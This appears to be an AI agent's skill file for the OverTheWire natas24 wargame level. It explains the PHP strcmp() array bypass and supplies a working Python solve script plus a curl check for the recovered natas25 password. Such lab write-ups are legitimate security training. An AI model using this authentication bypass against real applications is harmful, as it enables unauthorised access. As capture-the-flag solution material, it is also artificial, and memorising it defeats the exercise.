---
name: natas-24
description: >-
  Use when solving OverTheWire natas24: given natas24 credentials, exploit the
  strcmp() array bug by sending passwd[]=x (strcmp on an array returns NULL so
  !strcmp passes), and print natas25's password.
---
# natas24

Solve OverTheWire **natas24** and print **natas25's** password.

## Weakness

The check is `!strcmp($_REQUEST["passwd"], <secret>)`. In this PHP version,
`strcmp()` called on a non-string (an **array**) emits a warning and returns
`NULL`, and `!NULL` is **true**. So passing `passwd` as an array bypasses the
comparison without knowing the password.

## Approach

Request the page with `passwd[]=x` (any array value) and read natas25's password
out of the `Password: <pw>` line.

## Run

Inputs: natas24 username and password. On this setup the natas hosts are only
reachable from the user's desktop (machine x1c), so run the script there.

```bash
python3 solve.py <natas24_password>
```

`solve.py`:

```python
#!/usr/bin/env python3
import sys, re, urllib.request, base64

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas24_password>")
URL  = 'http://natas24.natas.labs.overthewire.org/?passwd[]=x'
AUTH = base64.b64encode(f'natas24:{PW}'.encode()).decode()

def fetch():
    r = urllib.request.Request(URL)
    r.add_header('Authorization', 'Basic ' + AUTH)
    for _ in range(4):                    # retry transient drops (IPS on path)
        try:
            return urllib.request.urlopen(r, timeout=15).read().decode(errors='replace')
        except Exception:
            pass
    return ''

body = fetch()
m = re.search(r'Password:\s*([^\s<]+)', body)
print(m.group(1) if m else 'NOT FOUND')
```

## Verify

Confirm the recovered password authenticates to natas25 (expect HTTP 200):

```bash
curl -s -o /dev/null -w "%{http_code}\n" -u "natas25:<printed_password>" \
  http://natas25.natas.labs.overthewire.org/
```
